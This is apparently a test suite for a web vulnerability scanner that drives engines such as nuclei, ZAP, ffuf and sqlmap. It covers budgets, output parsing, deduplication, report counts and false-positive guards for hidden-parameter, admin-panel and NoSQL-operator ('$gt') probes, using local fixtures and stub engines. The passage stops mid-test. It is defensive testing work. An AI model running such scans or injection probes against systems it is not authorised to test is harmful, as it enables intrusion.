  const binDir = path.join(os.homedir(), 'workspace', 'tools', 'pentest', 'bin');
  const present = ['sqlmap', 'commix', 'nikto', 'ffuf', 'dalfox', 'katana', 'httpx']
    .filter((tool) => fs.existsSync(path.join(binDir, tool)));
  // Nuclei/ZAP auto-detect from their own dirs in dev mode.
  const pentestDir = path.join(os.homedir(), 'workspace', 'tools', 'pentest');
  if (fs.existsSync(path.join(pentestDir, 'nuclei', 'nuclei'))
    || fs.existsSync(path.join(binDir, 'nuclei'))) present.push('nuclei');
  if (fs.existsSync(path.join(pentestDir, 'zap', 'zap.sh'))
    || fs.existsSync(path.join(binDir, 'zap.sh'))) present.push('zap');
  if (!present.length) {
    t.skip('no local pentest binaries installed');
    return;
  }
  if (process.env.PANGOLINE_TEST_REAL_ENGINES !== '1') {
    // Real engines take minutes; opt in explicitly:
    // PANGOLINE_TEST_REAL_ENGINES=1 node --experimental-sqlite --test test/security-test.test.js
    t.skip('set PANGOLINE_TEST_REAL_ENGINES=1 to run real engines (minutes)');
    return;
  }
  const { run, results, durationMs } = await deepRun(t, { protected: false, realEngines: true });
  assert.equal(run.status, 'complete', JSON.stringify(run));
  assert.equal(run.progress.done, results.length);
  assert.equal(run.progress.total, results.length);
  for (const tool of ['httpx', 'katana', 'ffuf', 'nuclei', 'dalfox', 'sqlmap', 'commix', 'nikto', 'zap', 'nmap']) {
    const row = byId(results, `engine:${tool}`);
    assert.ok(row, `engine row for ${tool}`);
    t.diagnostic(`engine:${tool} ${row.status}: ${row.evidence}`);
  }
  t.diagnostic(`deep real-engines: ${results.length} checks, ${run.requestsMade} built-in requests, ${durationMs}ms, counts ${JSON.stringify(run.counts)}`);
  // At least the fast engines must actually have run (not absent).
  for (const tool of ['httpx', 'ffuf']) {
    if (present.includes(tool)) {
      assert.match(byId(results, `engine:${tool}`).evidence, new RegExp(`engine:${tool} ran`));
    }
  }
  // Full-tree Nuclei and headless ZAP, when installed, must have
  // actually run (never the old scoped / not-driven rows).
  if (present.includes('nuclei')) {
    assert.match(byId(results, 'engine:nuclei').evidence,
      /engine:nuclei ran full http template tree/);
    assert.doesNotMatch(byId(results, 'engine:nuclei').evidence, /scoped/);
  }
  if (present.includes('zap')) {
    assert.match(byId(results, 'engine:zap').evidence,
      /engine:zap ran automation plan/);
    assert.doesNotMatch(byId(results, 'engine:zap').evidence, /not driven/);
  }
});

// ---------- external engines: budgets, parsers, fake binaries ----------

test('engine budgets/timeouts, ffuf wordlist, Nuclei/ZAP parsers and dedupe keys', (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  assert.equal(ENGINE_BUDGET_DEFAULT_MS, 3960000);
  assert.deepEqual({ ...ENGINE_TIMEOUTS_MS }, {
    httpx: 60000, katana: 120000, ffuf: 240000, nuclei: 900000,
    dalfox: 180000, sqlmap: 600000, commix: 420000, nikto: 240000,
    zap: 900000, nmap: 300000,
  });
  // Budget covers every per-engine cap: no engine starved, and
  // the full Nuclei tree (900s at 150 req/s) can complete rather
  // than timing out partial by construction (old 10/s x 300s
  // allowed at most 3,000 requests for ~11.5k templates).
  assert.equal(ENGINE_BUDGET_DEFAULT_MS,
    Object.values(ENGINE_TIMEOUTS_MS).reduce((a, b) => a + b, 0));
  assert.deepEqual({ ...ENGINE_RATE_LIMITS }, {
    httpx: 50, katana: 50, ffuf: 50, nuclei: 150,
    nucleiConcurrency: 25,
  });
  assert.ok(ENGINE_RATE_LIMITS.nuclei
    * (ENGINE_TIMEOUTS_MS.nuclei / 1000) > 100000,
    'Nuclei rate x cap must cover the full template tree');
  // Deep deadline must fit built-in phases + the engine budget.
  assert.ok(LIMITS.deepDeadlineMs >= ENGINE_BUDGET_DEFAULT_MS + 5 * 60 * 1000,
    `deepDeadlineMs ${LIMITS.deepDeadlineMs}`);
  assert.equal(ENGINE_FINDING_ROW_CAP, 50);
  assert.ok(FFUF_WORDLIST.length >= 190 && FFUF_WORDLIST.length <= 260,
    `built-in ffuf wordlist ${FFUF_WORDLIST.length} words`);
  assert.equal(new Set(FFUF_WORDLIST).size, FFUF_WORDLIST.length, 'wordlist unique');

  // Nuclei parse: dedupe template-id+matched path (query ignored).
  const nuclei = parseNucleiOutput([
    JSON.stringify({ 'template-id': 'missing-x-frame-options', 'matched-at': 'http://t/?a=1', info: { name: 'Missing X-Frame-Options', severity: 'low' } }),
    JSON.stringify({ 'template-id': 'missing-x-frame-options', 'matched-at': 'http://t/?b=2', info: { name: 'Missing X-Frame-Options', severity: 'low' } }),
    JSON.stringify({ 'template-id': 'missing-x-frame-options', 'matched-at': 'http://t/admin', info: { name: 'Missing X-Frame-Options', severity: 'low' } }),
    'not json',
  ].join('\n'));
  assert.equal(nuclei.rawCount, 3);
  assert.equal(nuclei.findings.length, 2);
  assert.equal(nuclei.duplicates, 1);

  // ZAP parse: dedupe pluginid+URL path across instances.
  const zap = parseZapReport(JSON.stringify({
    site: [{
      alerts: [
        { pluginid: '10020', name: 'Missing Anti-clickjacking Header', riskdesc: 'Medium (Low)',
          instances: [{ uri: 'http://t/' }, { uri: 'http://t/?x=1' }, { uri: 'http://t/admin' }] },
        { pluginid: '40012', name: 'Cross Site Scripting (Reflected)', riskdesc: 'High (Medium)',
          instances: [{ uri: 'http://t/search?q=1' }] },
      ],
    }],
  }));
  assert.equal(zap.rawCount, 4);
  assert.equal(zap.findings.length, 3);
  assert.equal(zap.duplicates, 1);
  assert.equal(zap.findings[2].severity, 'high');
  assert.equal(parseZapReport('not json'), null);
  assert.equal(parseZapReport(''), null);

  // Cross-engine key: same issue, different engine wording, same path.
  assert.equal(
    normalizeEngineFindingKey('Missing X-Frame-Options missing-x-frame-options', '/'),
    normalizeEngineFindingKey('Missing Anti-clickjacking Header 10020', 'http://t/?x=1'));
  assert.notEqual(
    normalizeEngineFindingKey('Missing X-Frame-Options', '/'),
    normalizeEngineFindingKey('Missing X-Frame-Options', '/admin'));
  assert.notEqual(
    normalizeEngineFindingKey('SQL Injection', '/search'),
    normalizeEngineFindingKey('Cross Site Scripting (Reflected)', '/search'));

  // Template resolution: full tree root -> http/ (full), http/ ->
  // full, a scoped subdir -> operator tree (not full), missing ->
  // missing, dev auto-detection -> full http tree.
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pangoline-templates-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const root = path.join(dir, 'nuclei-templates');
  for (const sub of ['http/exposures', 'http/cves', 'dns']) {
    fs.mkdirSync(path.join(root, sub), { recursive: true });
  }
  fs.writeFileSync(path.join(root, 'http/exposures/a.yaml'), 'id: a\n');
  fs.writeFileSync(path.join(root, 'http/cves/b.yml'), 'id: b\n');
  fs.writeFileSync(path.join(root, 'http/cves/notes.txt'), 'x\n');
  fs.writeFileSync(path.join(root, 'dns/c.yaml'), 'id: c\n');
  const fromRoot = resolveNucleiTemplates(
    { env: { PANGOLINE_NUCLEI_TEMPLATES: root }, allowLocal: false });
  assert.equal(fromRoot.fullTree, true);
  assert.deepEqual(fromRoot.entries, [path.join(root, 'http')]);
  assert.equal(countTemplateFiles(fromRoot.entries), 2, 'http templates only');
  const fromHttp = resolveNucleiTemplates(
    { env: { PANGOLINE_NUCLEI_TEMPLATES: path.join(root, 'http') }, allowLocal: false });
  assert.equal(fromHttp.fullTree, true);
  const scoped = resolveNucleiTemplates({
    env: { PANGOLINE_NUCLEI_TEMPLATES: path.join(root, 'http', 'exposures') },
    allowLocal: false,
  });
  assert.equal(scoped.fullTree, false);
  assert.ok(resolveNucleiTemplates(
    { env: { PANGOLINE_NUCLEI_TEMPLATES: path.join(dir, 'nope') }, allowLocal: false }).missing);
  const home = path.join(dir, 'home');
  fs.mkdirSync(path.join(home, 'workspace/tools/pentest/nuclei-templates/http/exposures'),
    { recursive: true });
  const auto = resolveNucleiTemplates({ env: { HOME: home }, allowLocal: true });
  assert.equal(auto.fullTree, true);
  assert.ok(auto.entries[0].endsWith(path.join('nuclei-templates', 'http')),
    'auto-detection uses the full http tree, not scoped subdirs');
  assert.equal(resolveNucleiTemplates({ env: { HOME: home }, allowLocal: false }), null);

  // Eligible counting subtracts intrusive/dos/fuzz-tagged
  // templates in every tags format the library uses; a tags key
  // outside info: is not template metadata.
  const tagDir = path.join(dir, 'tag-tree');
  fs.mkdirSync(tagDir, { recursive: true });
  const tpl = (name, body) => fs.writeFileSync(path.join(tagDir, name), body);
  tpl('plain.yaml', 'id: a\ninfo:\n  name: A\n  tags: cve,exposure\nhttp: []\n');
  tpl('dos.yaml', 'id: b\ninfo:\n  name: B\n  tags: dos,exposure\nhttp: []\n');
  tpl('bracket.yaml', "id: c\ninfo:\n  name: C\n  tags: [fuzz, cve]\nhttp: []\n");
  tpl('list.yaml', 'id: d\ninfo:\n  name: D\n  tags:\n    - intrusive\n    - cve\nhttp: []\n');
  tpl('quoted.yaml', 'id: e\ninfo:\n  name: E\n  tags: "exposure,misconfig"\nhttp: []\n');
  tpl('body-tags.yaml', 'id: f\ninfo:\n  name: F\nhttp:\n  - raw:\n      - |\n        tags: dos\n');
  tpl('no-info.yaml', 'id: g\nhttp: []\n');
  assert.deepEqual(countNucleiTemplates([tagDir]),
    { total: 7, excluded: 3, eligible: 4 });
  assert.equal(countNucleiTemplates([path.join(dir, 'missing')]), null);
});

test('countsOf: built-in + counted engine templates = total; minimum rules', () => {
  const stats = (over) => ({
    engine: 'x', label: 'X', unit: 'templates', run: null,
    matched: null, blocked: null, partial: false, counted: false,
    ran: false, excludedFromTotal: false, note: '', ...over,
  });
  const row = (checkId, status, engineStats = null) => ({
    checkId, category: 'c', title: checkId, status, severity: 'info',
    level: checkId.startsWith('engine:') ? 'engine' : 'deep',
    evidence: 'e', remediation: '', engineStats,
  });
  const results = [
    row('deep:a', 'blocked'), row('deep:b', 'finding'),
    row('manual:x', 'manual'),
    row('engine:nuclei', 'finding', stats({
      engine: 'nuclei', label: 'Nuclei', ran: true, run: 12000,
      matched: 10, blocked: 11990, counted: true, note: 'completed',
    })),
    row('engine:nuclei:t1', 'finding'), // matched outcome, not a check
    row('engine:zap', 'finding', stats({
      engine: 'zap', label: 'OWASP ZAP', unit: 'rules', ran: true,
      matched: 3, note: 'rule count not exposed by ZAP report, not counted',
    })),
    row('engine:katana', 'blocked', stats({
      engine: 'katana', label: 'katana', unit: 'URLs found', ran: true,
      matched: 5, excludedFromTotal: true, note: 'discovery only',
    })),
    row('engine:nikto', 'inconclusive', stats({
      engine: 'nikto', label: 'nikto', note: 'not run: engine absent',
    })),
  ];
  const counts = countsOf(results);
  assert.equal(counts.listedChecks, 8);
  assert.equal(counts.total, 8, 'total stays listed rows (back-compat)');
  assert.equal(counts.builtInChecks, 3);
  assert.equal(counts.engineChecksRun, 12000);
  assert.equal(counts.engineMatched, 10, 'uncounted ZAP matched excluded');
  assert.equal(counts.engineBlocked, 11990);
  assert.equal(counts.totalChecks, 12003);
  assert.equal(counts.builtInChecks + counts.engineChecksRun, counts.totalChecks);
  assert.equal(counts.totalIsMinimum, true, 'ZAP ran uncounted');

  // Absent + discovery engines alone never force a minimum.
  const clean = countsOf(results.filter(
    (r) => !['engine:zap', 'engine:nuclei:t1'].includes(r.checkId)));
  assert.equal(clean.totalIsMinimum, false);
  assert.equal(clean.totalChecks, 12003);

  // Partial counted engine (nikto-style) still makes it a minimum.
  const partial = countsOf([row('engine:nikto', 'finding', stats({
    engine: 'nikto', ran: true, run: 100, matched: 2, blocked: null,
    partial: true, counted: true, note: 'partial',
  }))]);
  assert.equal(partial.totalChecks, 100);
  assert.equal(partial.totalIsMinimum, true);

  // Old run: engine summary rows without stats = honest minimum,
  // total falls back to built-in checks.
  const old = countsOf([
    row('deep:a', 'blocked'),
    { ...row('engine:nuclei', 'blocked'), engineStats: undefined },
  ]);
  assert.equal(old.totalChecks, 1);
  assert.equal(old.engineChecksRun, 0);
  assert.equal(old.totalIsMinimum, true);

  // Markdown: total, split, per-engine table with not counted/partial.
  const md = buildMarkdownReport({
    id: 'run-1', targetType: 'url', target: 'https://example.test',
    profile: 'deep-deterministic', status: 'complete',
    createdAt: '2026-12-26T00:00:00Z', completedAt: null, requestsMade: 10,
  }, results);
  assert.match(md, /Total checks counted: at least 12003/);
  assert.match(md, /Built-in checks: 3/);
  assert.match(md, /Engine templates\/rules run \(counted\): 12000/);
  assert.match(md, /Engine matched: 10/);
  assert.match(md, /Engine blocked \/ no match: 11990/);
  assert.match(md, /Listed result rows: 8/);
  assert.match(md, /\| Engine \| Unit \| Run \| Matched \| Blocked \| Note \|/);
  assert.match(md, /\| Nuclei \| templates \| 12000 \| 10 \| 11990 \| completed \|/);
  assert.match(md, /\| OWASP ZAP \| rules \| not counted \| 3 \| — \|/);
  assert.match(md, /\| nikto \| templates \| not counted \| — \| — \| not run: engine absent \|/);
});

test('false-positive guards: hidden params need differential evidence, panels need distinction, block pages ignored', () => {
  const res = (status, text, headers = {}) => ({ status, text, headers });
  const home = res(200, '<html><body>debug config environment settings '
    + 'for your workspace, updated 2026-12-29 10:00:00, visit 12345</body></html>');
  const homeLater = res(200, '<html><body>debug config environment settings '
    + 'for your workspace, updated 2026-12-29 10:05:00, visit 12399</body></html>');
  // Ordinary debug/config/environment wording + a changed
  // timestamp/counter on a 200 is not an unlock.
  assert.equal(assessHiddenParamProbe(
    { baseline: home, control: home, probe: homeLater }).candidate, false);
  // A strong marker already on the baseline/control is page
  // content, not a parameter unlock.
  const docs = res(200, '<html><body>how to read a stack trace</body></html>');
  assert.equal(assessHiddenParamProbe(
    { baseline: docs, control: docs, probe: docs }).candidate, false);
  const rotating = res(200, '<html><body>stack trace tips banner</body></html>');
  assert.equal(assessHiddenParamProbe(
    { baseline: home, control: rotating, probe: rotating }).candidate, false,
  'marker present in control response is not differential evidence');
  // Genuine differential: strong markers only in the probe.
  const unlocked = assessHiddenParamProbe({
    baseline: home, control: home,
    probe: res(200, '<html><body>admin dashboard stack trace environment variables</body></html>'),
  });
  assert.equal(unlocked.candidate, true);
  assert.ok(unlocked.markers.includes('stack trace'));
  // Rate-limit/block answers are never candidates.
  assert.equal(assessHiddenParamProbe({
    baseline: home, control: home,
    probe: res(429, 'Too Many Requests stack trace'),
  }).candidate, false);
  assert.equal(assessHiddenParamProbe({
    baseline: res(429, 'Too Many Requests'), control: home,
    probe: res(200, 'admin dashboard'),
  }).undecidable, true);

  // Panels: generic login and indistinguishable surfaces are not
  // findings; only a distinct fingerprinted panel is.
  const notFound = res(404, 'nope');
  assert.equal(assessPanelSurface({
    path: '/wp-login.php', catchAll: notFound,
    res: res(200, '<form><input type="password">login</form>'),
  }).kind, 'generic-login');
  assert.equal(assessPanelSurface({
    path: '/grafana', catchAll: notFound,
    res: res(200, '<form><input type="password">SSO login</form>'),
  }).kind, 'ambiguous', 'generic auth form at a panel path proves no panel');
  assert.equal(assessPanelSurface({
    path: '/phpmyadmin', catchAll: notFound,
    res: res(200, '<html><body>phpMyAdmin login password</body></html>'),
  }).kind, 'distinct-panel');
  const spaShell = '<html><body>app shell grafana kibana jenkins '
    + 'marketing navigation dashboard home settings profile</body></html>';
  assert.equal(assessPanelSurface({
    path: '/grafana', catchAll: res(200, spaShell), res: res(200, spaShell),
  }).kind, 'ambiguous', 'catch-all shell mentioning a panel is not a panel');
  assert.equal(assessPanelSurface({
    path: '/grafana', catchAll: notFound,
    res: res(200, '<html><head><title>Our stack</title></head><body>'
      + 'We monitor with Grafana dashboards and alerts for customers.</body></html>'),
  }).kind, 'ambiguous', 'panel name in body copy alone is not a panel surface');
  assert.equal(assessPanelSurface({
    path: '/grafana', catchAll: notFound,
    res: res(200, '<html><head><title>Grafana</title></head><body>app</body></html>'),
  }).kind, 'distinct-panel', 'panel name in title is panel context');
  assert.equal(assessPanelSurface({
    path: '/grafana', catchAll: notFound, res: res(401, 'auth required'),
  }).kind, 'gated');
  assert.equal(assessPanelSurface({
    path: '/grafana', catchAll: notFound, res: res(429, 'Too Many Requests'),
  }).kind, 'blocked-response');

  // Block detection: 429 always; WAF/challenge 403/503 shapes;
  // a plain 403/500 is not a block page.
  assert.equal(isBlockResponse(res(429, 'MongoError')), true);
  assert.equal(isBlockResponse(res(403, 'Attention Required! Cloudflare')), true);
  assert.equal(isBlockResponse(res(503, 'slow down', { 'retry-after': '30' })), true);
  assert.equal(isBlockResponse(res(403, 'forbidden')), false);
  assert.equal(isBlockResponse(res(500, 'MongoError')), false);
  assert.equal(isBlockResponse(res(200, 'rate limit settings')), false);
});

test('countsOf headline is distinct: engine summary not double-counted beside its finding rows', () => {
  const row = (checkId, status) => ({
    checkId, category: 'c', title: checkId, status, severity: 'info',
    level: checkId.startsWith('engine:') ? 'engine' : 'deep',
    evidence: 'e', remediation: '', engineStats: null,
  });
  const counts = countsOf([
    row('deep:a', 'finding'),
    row('deep:a', 'finding'), // duplicate row collapses
    row('deep:b', 'blocked'),
    row('engine:nuclei', 'finding'), // summary of the rows below
    row('engine:nuclei:tpl-1', 'finding'),
    row('engine:nuclei:tpl-2', 'finding'),
    row('engine:nuclei:tpl-2', 'finding'), // duplicate finding row
    row('engine:nikto', 'finding'), // summary-only engine: counts once
    row('engine:zap', 'inconclusive'),
    row('engine:zap', 'inconclusive'), // duplicate summary collapses
    row('engine:katana', 'blocked'),
  ]);
  assert.equal(counts.finding, 4, 'deep:a + 2 nuclei rows + nikto summary');
  assert.equal(counts.vulnerability, 4);
  assert.equal(counts.engineSummaryRowsExcluded, 1);
  assert.equal(counts.blocked, 2, 'deep:b + katana summary');
  assert.equal(counts.inconclusive, 1);
  assert.equal(counts.builtInChecks, 2, 'distinct non-engine checkIds');
  assert.equal(counts.listedChecks, 11, 'listed rows stay raw');
  const md = buildMarkdownReport({
    id: 'run-2', targetType: 'url', target: 'https://example.test',
    profile: 'deep-deterministic', status: 'complete',
    createdAt: '2026-12-29T00:00:00Z', completedAt: null, requestsMade: 1,
  }, [row('engine:nuclei', 'finding'), row('engine:nuclei:tpl-1', 'finding')]);
  assert.match(md, /Vulnerability found: 1/);
  assert.match(md, /## Vulnerability found \(1 distinct; 2 listed row\(s\)\)/);
});

test('false-positive fixture: wording homepage, generic logins, 429 NoSQL answers are not findings', async (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  let visits = 0;
  const server = http.createServer((req, res) => {
    const url = new URL(req.url, 'http://fixture');
    const send = (status, text) => {
      res.writeHead(status, { 'content-type': 'text/html' });
      res.end(text);
    };
    if (url.pathname === '/') {
      visits += 1;
      // Debug/config/environment wording and a changing counter:
      // the old probe called ?debug=1 an unlock on this page.
      return send(200, '<html><body>debug config environment settings '
        + `for your workspace, visit ${visits} `
        + '<a href="/search?q=hello">search</a></body></html>');
    }
    if (url.pathname === '/search') {
      const operator = [...url.searchParams.keys()]
        .some((k) => k.includes('[$gt]'))
        || (url.searchParams.get('q') || '').includes('$gt');
      // Block page even carries a NoSQL error word: it must be
      // ignored, not counted as a marker or as exercised.
      if (operator) return send(429, 'Too Many Requests: MongoError rate limit');
      return send(200, '<html><body>results</body></html>');
    }
    if (url.pathname === '/wp-login.php') {
      return send(200, '<html><body><form><input name="pwd" '
        + 'type="password">login</form></body></html>');
    }
    if (url.pathname === '/phpmyadmin' || url.pathname === '/phpmyadmin/') {
      // Indistinguishable generic SSO form: no panel fingerprint.
      return send(200, '<html><body><form><input name="pwd" '
        + 'type="password">sign in</form></body></html>');
    }
    return send(404, 'nope');
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  t.after(() => new Promise((done) => {
    server.close(done);
    if (server.closeAllConnections) server.closeAllConnections();
  }));
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'pgl-fp-home-'));
  t.after(() => fs.rmSync(home, { recursive: true, force: true }));
  const { results } = await runUrlSecurityTest({
    url: `http://127.0.0.1:${server.address().port}/`,
    allowLocal: true,
    env: { HOME: home },
  });
  const hidden = byId(results, 'deep:backdoor-hidden-params');
  assert.equal(hidden.status, 'blocked', hidden.evidence);
  assert.match(hidden.evidence, /baseline GET \/ -> 200/);
  assert.match(hidden.evidence, /control GET \/\?pgl_control_/);
  const panel = byId(results, 'deep:backdoor-default-creds-surface');
  assert.equal(panel.status, 'inconclusive', panel.evidence);
  assert.match(panel.evidence, /default credentials NOT proven/);
  assert.match(panel.evidence, /generic login page\(s\) at \/wp-login\.php/);
  const nosql = byId(results, 'deep:nosql-operator');
  assert.equal(nosql.status, 'inconclusive', nosql.evidence);
  assert.match(nosql.evidence, /rate-limit\/block response\(s\) ignored/);
});

function fakeEngine(dir, name, body) {
  const fs = require('node:fs');
  const path = require('node:path');
  const file = path.join(dir, name);
  fs.writeFileSync(file, `#!/usr/bin/env node\n'use strict';\n${body}\n`);
  fs.chmodSync(file, 0o755);
  return file;
}

test('fake engines: full-tree Nuclei, headless ZAP, ffuf wordlist, dedupe/cap, no credentials', async (t) => {
  const fs = require('node:fs');
  const os = require('node:os');
  const path = require('node:path');
  const target = await fixtureServer(t, { protected: false });
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pangoline-fake-engines-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  // Full template tree: root with http/ (+ a dns/ template that
  // must not be counted/run as http).
  const templatesRoot = path.join(dir, 'nuclei-templates');
  for (const sub of ['http/exposures', 'http/misconfiguration', 'http/cves', 'dns']) {
    fs.mkdirSync(path.join(templatesRoot, sub), { recursive: true });
  }
  fs.writeFileSync(path.join(templatesRoot, 'http/exposures/a.yaml'), 'id: a\n');
  fs.writeFileSync(path.join(templatesRoot, 'http/misconfiguration/b.yaml'), 'id: b\n');
  fs.writeFileSync(path.join(templatesRoot, 'http/cves/c.yaml'), 'id: c\n');
  fs.writeFileSync(path.join(templatesRoot, 'dns/d.yaml'), 'id: d\n');
  // 57 more eligible http templates (60 eligible total) plus 3
  // excluded-tag templates that are in the tree but never run.
  for (let i = 0; i < 57; i += 1) {
    fs.writeFileSync(path.join(templatesRoot, `http/cves/t${i}.yaml`),
      `id: t${i}\ninfo:\n  tags: cve\n`);
  }
  fs.writeFileSync(path.join(templatesRoot, 'http/cves/dos.yaml'),
    'id: dos\ninfo:\n  tags: dos,exposure\n');
  fs.writeFileSync(path.join(templatesRoot, 'http/cves/intrusive.yaml'),
    'id: intrusive\ninfo:\n  tags:\n    - intrusive\n    - cve\n');
  fs.writeFileSync(path.join(templatesRoot, 'http/cves/fuzz.yaml'),
    'id: fuzz\ninfo:\n  tags: [fuzz, cve]\n');

  const record = (name) => `require('node:fs').writeFileSync(${JSON.stringify(path.join(dir, name))}, JSON.stringify(process.argv.slice(2)));`;
  const nucleiBin = fakeEngine(dir, 'fake-nuclei', `
    ${record('nuclei-args.json')}
    const line = (id, name, at, severity) => JSON.stringify({
      'template-id': id, 'matched-at': at, info: { name, severity } });
    const out = [
      line('missing-x-frame-options', 'Missing X-Frame-Options Header', process.argv[3] + '?a=1', 'low'),
      line('missing-x-frame-options', 'Missing X-Frame-Options Header', process.argv[3] + '?b=2', 'low'),
    ];
    for (let i = 0; i < 55; i += 1) {
      out.push(line('fake-template-' + i, 'Fake Template ' + i, process.argv[3] + 'p' + i, 'info'));
    }
    process.stdout.write(out.join('\\n') + '\\n');`);
  const zapBin = fakeEngine(dir, 'fake-zap.sh', `
    ${record('zap-args.json')}
    const plan = require('node:fs').readFileSync(process.argv[process.argv.indexOf('-autorun') + 1], 'utf8');
    require('node:fs').writeFileSync(${JSON.stringify('zap-plan.txt')}, plan);
    const target = (plan.match(/url: "([^"]+)"/) || [])[1];
    require('node:fs').writeFileSync('report.json', JSON.stringify({ site: [{ alerts: [
      { pluginid: '10020', name: 'Missing Anti-clickjacking Header', riskdesc: 'Medium (Low)',
        instances: [{ uri: target }, { uri: target + '?x=1' }] },
      { pluginid: '40012', name: 'Cross Site Scripting (Reflected)', riskdesc: 'High (Medium)',
        instances: [{ uri: target + 'search?q=1' },
          { uri: target + 'search?q=2' }] },
    ] }] }));`);
  const ffufBin = fakeEngine(dir, 'fake-ffuf', `
    ${record('ffuf-args.json')}
    const args = process.argv.slice(2);
    const wordlist = args[args.indexOf('-w') + 1];
    const words = require('node:fs').readFileSync(wordlist, 'utf8')
      .split('\\n').filter(Boolean).length;
    require('node:fs').writeFileSync(${JSON.stringify(path.join(dir, 'ffuf-words.json'))},
      JSON.stringify({ words }));
    process.stdout.write(JSON.stringify({
      input: { FUZZ: Buffer.from('debug').toString('base64') }, status: 200 }) + '\\n');`);

  const secret = 'fake-engine-credential-9f3a';
  const phases = [];
  const { results } = await runUrlSecurityTest({
    url: `${target}/`,
    allowLocal: true,
    onPhase: (phase) => phases.push(phase),
    maxRequests: 20, // built-in probes capped; engines still run
    testAccounts: [{ label: 'fake', username: 'alice', password: secret }],
    env: {
      HOME: dir,
      PANGOLINE_NUCLEI_BIN: nucleiBin,
      PANGOLINE_NUCLEI_TEMPLATES: templatesRoot,
      PANGOLINE_ZAP_BIN: zapBin,
      PANGOLINE_FFUF_BIN: ffufBin,
    },
  });

  // Nuclei: full http tree, rate/concurrency/tag caps, dedupe, cap.
  const nucleiArgs = JSON.parse(fs.readFileSync(path.join(dir, 'nuclei-args.json'), 'utf8'));
  assert.equal(nucleiArgs[nucleiArgs.indexOf('-t') + 1], path.join(templatesRoot, 'http'));
  assert.equal(nucleiArgs[nucleiArgs.indexOf('-rl') + 1], '150');
  assert.equal(nucleiArgs[nucleiArgs.indexOf('-c') + 1], '25');
  assert.ok(nucleiArgs.includes('-nmhe'),
    'host-error skipping disabled: no silent partial-as-complete');
  assert.equal(nucleiArgs[nucleiArgs.indexOf('-etags') + 1], 'intrusive,dos,fuzz');
  const nucleiRow = byId(results, 'engine:nuclei');
  assert.equal(nucleiRow.status, 'finding');
  assert.match(nucleiRow.evidence, /engine:nuclei ran full http template tree/);
  assert.match(nucleiRow.evidence, /63 template file\(s\) in tree, 3 filtered out, 60 eligible/);
  assert.match(nucleiRow.evidence, /60 templates run, 56 matched, 4 blocked\/no match/);
  assert.deepEqual(
    (({ run, matched, blocked, partial, counted, ran }) =>
      ({ run, matched, blocked, partial, counted, ran }))(nucleiRow.engineStats),
    { run: 60, matched: 56, blocked: 4, partial: false, counted: true, ran: true });
  assert.equal(nucleiRow.engineStats.unit, 'templates');
  assert.ok(results.filter((r) => r.checkId.startsWith('engine:nuclei:'))
    .every((r) => r.engineStats === null), 'finding rows carry no stats');
  assert.match(nucleiRow.evidence, /57 raw match\(es\) deduped by template-id\+matched path to 56 finding\(s\)/);
  assert.match(nucleiRow.evidence, /50 row\(s\) emitted, 6 more deduped finding\(s\) over the 50-row cap/);
  assert.equal(results.filter((r) => r.checkId.startsWith('engine:nuclei:')).length, 50);
  assert.ok(results.some((r) => r.checkId.startsWith('engine:nuclei:missing-x-frame-options')));

  // ZAP: automation-plan argv, report parsed, within-
  // engine dedupe, cross-engine clickjacking duplicate suppressed.
  const zapArgs = JSON.parse(fs.readFileSync(path.join(dir, 'zap-args.json'), 'utf8'));
  assert.equal(zapArgs[0], '-cmd');
  assert.equal(zapArgs[1], '-dir');
  assert.ok(zapArgs[2].endsWith('zap-home'), zapArgs[2]);
  assert.equal(zapArgs[3], '-autorun');
  assert.ok(path.isAbsolute(zapArgs[4]) && zapArgs[4].endsWith('plan.yaml'), zapArgs[4]);
  assert.ok(!zapArgs.includes('-quickurl'), 'no quickurl scan');
  const zapRow = byId(results, 'engine:zap');
  assert.equal(zapRow.status, 'finding', zapRow.evidence);
  assert.match(zapRow.evidence, /engine:zap ran automation plan/);
  assert.match(zapRow.evidence, /4 alert instance\(s\) deduped by pluginid\+URL path to 2 finding\(s\)/);
  assert.match(zapRow.evidence, /1 row\(s\) emitted/);
  assert.match(zapRow.evidence, /1 duplicate\(s\) of finding\(s\) already reported by nuclei suppressed/);
  assert.deepEqual(
    (({ run, matched, blocked, counted, ran }) =>
      ({ run, matched, blocked, counted, ran }))(zapRow.engineStats),
    { run: null, matched: 2, blocked: null, counted: false, ran: true });
  assert.match(zapRow.engineStats.note, /rule count not exposed by ZAP report, not counted/);
  const zapFindings = results.filter((r) => r.checkId.startsWith('engine:zap:'));
  assert.equal(zapFindings.length, 1);
  assert.match(zapFindings[0].checkId, /^engine:zap:40012-/);
  assert.match(zapFindings[0].evidence, /engine:zap actually ran/);

  // ffuf: bundled SecLists wordlist actually handed to the binary.
  const ffufWords = JSON.parse(fs.readFileSync(path.join(dir, 'ffuf-words.json'), 'utf8'));
  assert.ok(ffufWords.words >= 4000, `bundled wordlist ${ffufWords.words} words`);
  const ffufRow = byId(results, 'engine:ffuf');
  assert.equal(ffufRow.status, 'finding', ffufRow.evidence);
  assert.match(ffufRow.evidence,
    new RegExp(`bundled SecLists common-paths wordlist \\(\\d+ words\\), rate 50/s`));
  assert.match(ffufRow.evidence, /\/debug -> 200/);
  assert.equal(ffufRow.engineStats.unit, 'paths tried');
  assert.equal(ffufRow.engineStats.run, ffufWords.words);
  assert.equal(ffufRow.engineStats.matched, 1);
  assert.equal(ffufRow.engineStats.blocked, ffufWords.words - 1);
  assert.equal(ffufRow.engineStats.counted, true);

  // Progress: each engine reports engine-N-of-10 while it runs
  // (Nuclei is 4th), then the phase returns to abuse-limits.
  assert.ok(phases.includes('engine-4-of-10'), phases.join(','));
  assert.ok(phases.includes('engine-10-of-10'), phases.join(','));
  assert.equal(phases[phases.length - 1], 'abuse-limits');

  // Absent engines stay inconclusive; credentials reach no engine.
  for (const tool of ['httpx', 'katana', 'dalfox', 'sqlmap', 'commix', 'nikto', 'nmap']) {
    assert.equal(byId(results, `engine:${tool}`).status, 'inconclusive', tool);
    assert.match(byId(results, `engine:${tool}`).evidence, new RegExp(`engine:${tool} absent`));
    assert.equal(byId(results, `engine:${tool}`).engineStats.ran, false, tool);
